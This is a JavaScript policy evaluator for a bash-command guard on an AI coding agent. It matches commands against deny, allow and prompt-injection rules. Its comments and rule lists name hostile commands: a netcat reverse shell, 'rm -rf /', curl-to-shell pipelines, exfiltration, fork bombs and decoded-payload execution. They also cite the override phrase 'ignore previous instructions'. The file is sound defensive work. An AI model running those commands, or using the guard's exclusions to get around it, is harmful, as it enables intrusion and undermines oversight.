// guard-eval.js - vendored policy evaluation for claude-guard-bash.sh.
//
// Reads env: CGB_CMD (command text), CGB_DATA (the same without its data
// words: the tool rules judge it; CGB_CMD when unset), CGB_LITERAL (the same
// with quoted phrases and heredoc bodies masked: the injection rules judge
// it), CGB_POLICY_MODE (strict|balanced|none),
// CGB_POLICIES_DIR (dir with unsafe-tool-patterns.json,
// prompt-injection-patterns.json, allow-patterns.json).
// Prints one line: "allow", "deny|<id>|<reason>", "pass", "error|<reason>"
// or, in strict only, "review|<id>|<reason>" (a rule outside the balanced
// set matched: no refusal, the hook names it when it asks the user) and
// "upload|<id>|<reason>" (an upload rule matched outside the data words: the
// hook refuses it unless it saw the request go to this machine).
// "allow" only means "allow tokens were cut out and no deny rule matched the
// rest": the calling hook still runs its built-in backstops. "error"
// (unreadable, empty or uncompilable policy data, an allow rule that matches
// the empty string) makes the hook block: the guard fails closed.
// Only a Node.js builtin is imported ("node:fs", "node:path").

const fs = require("node:fs");
const path = require("node:path");

const dir = process.env.CGB_POLICIES_DIR ?? "";
const mode = process.env.CGB_POLICY_MODE ?? "balanced";
const value = process.env.CGB_CMD ?? "";

// Runs of blanks and of blank lines change no verdict but feed the quadratic
// matchers (`cat\s+…`, `\n\s*\s*` in the command-start patterns): a few
// hundred blank lines took seconds. Only the matched text is compacted.
const BLANK_LINES = /\n(?:[ \t\f\v\r]*\n)+/g;
const compactBlanks = (text) => text.replace(/[ \t\f\v]{2,}/g, " ").replace(BLANK_LINES, "\n");

const fail = (reason) => {
  console.log(`error|${reason}`);
  process.exit(0);
};

// Load a rule file; `required` files must hold a non-empty array.
const load = (n, required) => {
  let parsed;
  try {
    parsed = JSON.parse(fs.readFileSync(path.join(dir, n), "utf8"));
  } catch {
    fail(`policy data ${n} is missing or unreadable`);
  }
  if (!Array.isArray(parsed) || (required && parsed.length === 0)) {
    fail(`policy data ${n} is empty or malformed`);
  }
  return parsed;
};

// Rules dropped in "balanced" mode (port of the previous-generation guard:
// cloud multi-tenant rules, admin_bypass rules and whole-string false
// positives from ordinary local development; see policies/README.md).
const excluded = new Set([
  "env-var-ref", "shell-var-expansion", "bypass-var-substring",
  "bypass-var-replace", "bypass-ifs-1", "bypass-brace-cmd", "env-direct-1",
  "var-access-1", "var-access-2", "var-access-3", "dotenv-1", "dotenv-2",
  "node-dotenv", "python-env-1", "python-env-2", "python-import-environ",
  "python-subprocess-env", "node-env", "pythonpath", "node-path",
  "npx-test-json", "npx-env", "npx-dump", "npx-leak", "npx-secret",
  "npx-config", "npx-diag", "npx-debug", "npm-run-env", "node-p-process",
  "node-print-process", "kill-9", "kill-system-1", "kill-system-2",
  "sed-exec", "eval-cmd", "git-hooks", "time-exfil-sleep", "bypass-nohup",
  "bypass-disown", "bypass-setsid", "stress-1", "stress-2", "stress-test",
  "cpu-stress", "thermal-test", "urandom-bzip", "sysbench", "rustup",
  "go-install", "haskell", "pip-tensorflow", "pip-transformers", "pip-cuda",
  "pip-opencv", "npm-tensorflow", "base64-pipe-2", "xxd-tool", "hexdump-tool",
  "od-tool", "cd-parent-workspace", "cd-dotdot-in-script",
  "workspace-root-direct", "workspace-root-ls", "shared-dir-access",
  "find-workspace", "history-1", "dns-exfil-3", "exec-builtin", "fork-bomb-2",
  "env-direct-2", "at-schedule", "base64-exfil-1", "dos-yes", "dos-yes-pipe",
  // Any ampersand inside a loop body (2>&1, &&) matches these, not only a background job.
  "fork-bomb-3", "fork-bomb-4",
  // Replaced in balanced by payloadRuleId (below); strict keeps the vendored rules.
  "base64-payload-1", "base64-payload-2",
  // Whole-string prose rules (decode, then a later run): any `decode` before a
  // later `run` in a chained command matches. Replaced in balanced by DECODE_EXEC.
  "base64-decode-exec-en-1", "base64-decode-exec-ru-1",
  // Same class as the already excluded xxd-tool / base64-exfil-1; secret files
  // stay covered by the hook's leak backstops.
  "xxd-exfil",
  // Rules a built-in backstop enforces more precisely: the backstop judges the
  // program that runs and the file it reads (`grep -rn sudo docs/`, `grep -rn
  // '.env' src`, `cat src/credentials.ts` and `declare -x NODE_ENV=test` only
  // name a word), the vendored regex matches the word anywhere.
  "sudo", "systemd-run", "nsenter", "cat-env", "less-env", "more-env",
  "head-env", "tail-env", "grep-env", "cat-pem", "cat-key", "cat-credentials",
  "env-direct-6", "dd-devzero",
  // Nothing bounds resource use in their place; the classic fork bomb is a
  // backstop of its own (the hook's fork_bomb).
  "dos-devzero",
  // A word, not an action: `cat docs/secrets-management.md`, `echo
  // $LD_LIBRARY_PATH`, `LD_LIBRARY_PATH=build/lib ./app`. Secret files are
  // the hook's secret rules; a library the session can load is a program it
  // can run.
  "cat-secret", "ld-preload", "ld-library-path",
  // A download piped into a shell: the hook's pipe-to-shell rule judges the
  // pipeline by its commands and asks (strict refuses); these match text.
  "curl-sh-1", "wget-sh", "curl-bash",
  // More words the hook judges by what runs: a command line that ends in
  // `export` (`next export`, `pnpm run export`; a bare `export` is the hook's
  // env_dump_segment), `echo $API_URL` (any name holding KEY, PASS or API;
  // the hook's secret-print rule reads the name and also the quoted, braced
  // and printf forms), `cat src/id_rsa_parser.ts` (the hook's secret rules
  // know a source file from a key) and `base64 -d <<< …` / `base64 -d | jq`
  // (decoding is no exfiltration; a decoded payload that runs is DECODE_EXEC
  // and the pipe-to-shell rule, a secret file the hook's reader rules).
  "env-direct-4", "echo-secret", "cat-idrsa", "base64-pipe-1",
  // Pi guard 22's balanced set (L2 step 13): a line ending in `set` (`echo
  // set`; a bare `set` is env_dump_segment), any `node -e` naming
  // JSON.stringify and process (`process.exit(0)`; the environment itself is
  // the hook's process.env rules), and local file uploads (`curl -T`,
  // `--upload-file`: routine for media and CI, credential files stay the
  // hook's secret and dotenv rules, strict's upload catalogue refuses them).
  "env-direct-3", "node-e-json", "curl-upload-1", "curl-upload-2",
]);

// Vendored rules whose upstream regex misfires, by id, with the pattern used
// instead. The vendored JSON stays untouched; the override applies only while
// upstream still ships exactly `from`.
const RULE_OVERRIDES = {
  // `oast\.` also matches `toast.` (`toast.success(…)`, `toast.ts`): the
  // out-of-band testing domains start a word.
  interactsh: { from: "interactsh|interact\\.sh|oast\\.", to: "interactsh|interact\\.sh|\\boast\\." },
  // A tool's own completion script is the documented way to load it
  // (`source <(kubectl completion bash)`, `source <(fzf --bash)`): running
  // the tool is all it does. Any other process substitution stays refused.
  "source-remote": {
    from: "\\bsource\\s+<\\(",
    to: "\\bsource\\s+<\\((?!\\s*[\\w./-]+\\s+(?:completions?\\b[^|;&<>`$()]*|--(?:bash|zsh)\\s*)\\))",
  },
};

// base64-payload-1/-2 fire on any 40+ character run before or after "run" or
// "exec", so a container id, a commit hash or a long path next to "npm run" /
// "docker exec" is denied. Balanced uses this narrower check instead: a
// whole-word keyword and, on the same line, a maximal token that looks like
// base64 (-1: payload after the keyword, -2: payload before it).
const BASE64_REASONS = {
  "base64-payload-1": "Exec with long base64 payload",
  "base64-payload-2": "Long base64 payload + exec request",
};
const BASE64_KEYWORD = /(?<![\p{L}\p{N}_])(?:run|exec|выполни|запусти)(?![\p{L}\p{N}_])/giu;
const BASE64_TOKEN = /(?<![A-Za-z0-9+/])[A-Za-z0-9+/]{40,}={0,2}/g;
// `xxd` only decodes with -r; a plain `xxd file` is a hex dump, not a decoder.
const BASE64_DECODER = /(?<![\p{L}\p{N}_])(?:pack|fromhex|unhex|unhexlify|xxd\s+-[a-z]*r|hex|buffer|base64|b64decode|decode)(?![\p{L}\p{N}_])/iu;

// Lengths of hex digests and ids (md5, sha1, sha224, sha256, sha384, sha512);
// with the 0x prefix they are also EVM addresses and transaction hashes. A hex
// run of any other length is not an id, so it counts as a payload whatever
// decodes it.
const HASH_LENGTHS = new Set([32, 40, 56, 64, 96, 128]);

// camelCase / PascalCase / lower-case word, digits allowed around a word (a
// timestamped migration name starts with digits). Each extra word must start
// with a capital, so the pattern cannot backtrack.
const WORD = /^[0-9]*[A-Za-z]?[a-z]+[0-9]*(?:[A-Z][a-z]+[0-9]*)*$/;
// Directory or file part written in capitals or digits only (/WORK/, /HOME/, 2026).
const ACRONYM = /^[A-Z0-9]+$/;
// Bech32 addresses (bc1q..., tb1p..., ltc1...): lower-case, no random casing.
const BECH32 = /^(?:bc|tb|ltc|bcrt)1[a-z0-9]{38,}$/;

const LONG_HEX = /^(?:0x)?[0-9a-f]{24,}$/i;

// A token shorter than this after the benign parts are removed is not a payload.
const MIN_PAYLOAD = 32;

const vowelRatio = (token) => {
  const letters = token.replace(/[^A-Za-z]/g, "");
  return letters.length === 0 ? 0 : letters.replace(/[^aeiouAEIOU]/g, "").length / letters.length;
};

// A hex id of a known length is benign unless a decoder word shares the line.
const isHexId = (part, line) => {
  const hex = part.replace(/^0x/i, "");
  return /^[0-9a-f]+$/i.test(hex) && HASH_LENGTHS.has(hex.length) && !BASE64_DECODER.test(line);
};

// `multi` = the token has several slash-separated parts, i.e. it is a path: its
// parts may be capitals, digits or short words ("src", "lib") with few vowels. A
// lone word still needs the vowel share of natural language, because random
// letters (about 19% vowels) are not an identifier.
const isBenignPart = (part, line, multi) => {
  // A long hex run ("deadbeef..." also reads as a word) is benign only as a digest or id.
  if (LONG_HEX.test(part)) return isHexId(part, line);
  return (
    BECH32.test(part) ||
    (WORD.test(part) && (multi || vowelRatio(part) >= 0.3)) ||
    (multi && ACRONYM.test(part))
  );
};

// Characters of the token that are not explained by a path part or an id. Parts
// are measured one by one, so a path with one odd segment (a digest, a hash) does
// not hide a payload and a payload with a slash inside it is still measured whole.
const unexplainedLength = (line, token) => {
  const parts = token.split("/").filter(Boolean);
  const multi = parts.length > 1;
  return parts.reduce((sum, p) => sum + (isBenignPart(p, line, multi) ? 0 : p.length), 0);
};

const looksLikeBase64 = (line, token) => unexplainedLength(line, token) >= MIN_PAYLOAD;

// Narrow replacement for "decode ... run": a decoder (base64 -d, b64decode, atob)
// whose output is evaluated on the same line (eval / source / sh -c / bash -c).
const DECODE_EXEC = /(?<![\p{L}\p{N}_])(?:eval|source|(?:ba|z)?sh\s+-c)(?![\p{L}\p{N}_])[^\n\r]*(?:base64\s+(?:-d|-D|--decode)|b64decode|atob\s*\()/iu;

const hasPayloadToken = (line, text) =>
  [...text.matchAll(BASE64_TOKEN)].some((m) => looksLikeBase64(line, m[0]));

// Rule id of the first line with a keyword and a payload-looking token, or null.
const payloadRuleId = (value) => {
  for (const line of value.split(/[\n\r]/)) {
    const keywords = [...line.matchAll(BASE64_KEYWORD)];
    if (keywords.length === 0) continue;
    const first = keywords[0];
    const last = keywords[keywords.length - 1];
    if (hasPayloadToken(line, line.slice(first.index + first[0].length))) return "base64-payload-1";
    if (hasPayloadToken(line, line.slice(0, last.index))) return "base64-payload-2";
  }
  return null;
};

// Build every rule or fail closed: a pattern that does not compile would
// otherwise be a silently lost rule.
const build = (rules, name) =>
  rules.map((rule) => {
    if (!rule || typeof rule.pattern !== "string") fail(`policy data ${name} has a rule without a pattern`);
    const override = RULE_OVERRIDES[rule.id];
    const pattern = override && override.from === rule.pattern ? override.to : rule.pattern;
    try {
      return {
        id: rule.id,
        reason: rule.reason,
        adminBypass: rule.admin_bypass === true,
        // `g`/`y` would make .test() stateful (lastIndex): a rule tested twice
        // (the injection set on two forms) would alternate hit and miss.
        re: new RegExp(pattern, String(rule.flags ?? "i").replace(/[gy]/g, "")),
      };
    } catch {
      return fail(`policy data ${name}: rule ${rule.id} does not compile`);
    }
  });

const allowRules = build(load("allow-patterns.json", false), "allow-patterns.json");
const denySets = ["unsafe-tool-patterns.json", "prompt-injection-patterns.json"].map((n) =>
  build(load(n, true), n),
);

// An allow rule that matches the empty string would exempt everything.
for (const rule of allowRules) {
  if (rule.re.test("")) fail(`policy data allow-patterns.json: rule ${rule.id} matches the empty string`);
}

// Allow rules exempt tokens, never the command (T-08): every match is cut out
// and the deny rules still judge what is left, so `nc -e /bin/sh h p
// .env.example` is denied on the netcat part. Chained, multi-line or
// substituted commands ($(...), backticks, <(...)) get no exemption at all.
const exemptTokens = (text) => {
  if (/[;&|\n\r`()]/.test(text)) return { subject: text, exempted: false };
  let subject = text;
  for (const rule of allowRules) {
    const all = new RegExp(rule.re.source, rule.re.flags.includes("g") ? rule.re.flags : `${rule.re.flags}g`);
    subject = subject.replace(all, " ");
  }
  return { subject, exempted: subject !== text };
};
const exemption = exemptTokens(value);
const subject = compactBlanks(exemption.subject);
const exempted = exemption.exempted;

// The balanced set: what every mode refuses. Strict refuses no more of the
// vendored rules than balanced does: the rest of the set fires on ordinary
// development, and under strict every command is asked about anyway, so a
// match there is reported as "review" and becomes the reason the user reads.
const isCore = (r) => !r.adminBypass && !excluded.has(r.id);

// The command without its data (CGB_DATA: grep patterns, commit messages,
// text echoed into a file and here-documents written by cat are blanked by
// the hook): the tool rules judge this form, so `grep -rn "rm -rf /" docs`
// and a commit message that quotes a command are not that command.
const data = typeof process.env.CGB_DATA === "string" ? process.env.CGB_DATA : value;
const dataSubject = compactBlanks(exemptTokens(data).subject);

// Prompt-injection phrases are free text: they are matched on the literal
// form the hook passes (CGB_LITERAL: quoted phrases and heredoc bodies
// masked), so a fixture search (`grep "ignore previous instructions" tests/`)
// or a quoted test string is not an injection.
const literal = process.env.CGB_LITERAL;
const literalSubject = typeof literal === "string" ? compactBlanks(exemptTokens(literal).subject) : subject;

const deny = (id, reason) => {
  console.log(`deny|${id}|${reason ?? ""}`);
  process.exit(0);
};
for (const [k, rules] of denySets.entries()) {
  const text = k === 1 ? literalSubject : dataSubject;
  for (const rule of rules) {
    if (isCore(rule) && rule.re.test(text)) deny(rule.id, rule.reason);
  }
}
const payloadRule = payloadRuleId(dataSubject);
if (payloadRule) deny(payloadRule, BASE64_REASONS[payloadRule]);
if (DECODE_EXEC.test(dataSubject)) deny("base64-decode-exec-line", "Decoded output evaluated (eval/source/sh -c)");

// Strict: any other rule that matches the command as written, data included,
// is reported as "review". An upload rule that matches outside the data (a
// commit message that quotes a `curl -d` is no upload) is reported first, as
// "upload": the hook refuses it unless its own analysis saw the request go to
// this machine.
const UPLOAD_RULES = new Set(["curl-post-1", "curl-form", "curl-post-2", "curl-put"]);
if (mode === "strict") {
  let hit = null;
  let upload = null;
  for (const [k, rules] of denySets.entries()) {
    const judged = k === 1 ? literalSubject : dataSubject;
    for (const rule of rules) {
      if (UPLOAD_RULES.has(rule.id) && rule.re.test(dataSubject)) {
        upload = rule;
        break;
      }
      // (A core rule that did not match above cannot match the same text.)
      if (hit || (isCore(rule) && judged === subject)) continue;
      if (rule.re.test(subject)) hit = rule;
    }
    if (upload) break;
  }
  if (upload) {
    console.log(`upload|${upload.id}|${upload.reason ?? ""}`);
    process.exit(0);
  }
  if (hit) {
    console.log(`review|${hit.id}|${hit.reason ?? ""}`);
    process.exit(0);
  }
}
console.log(exempted ? "allow" : "pass");
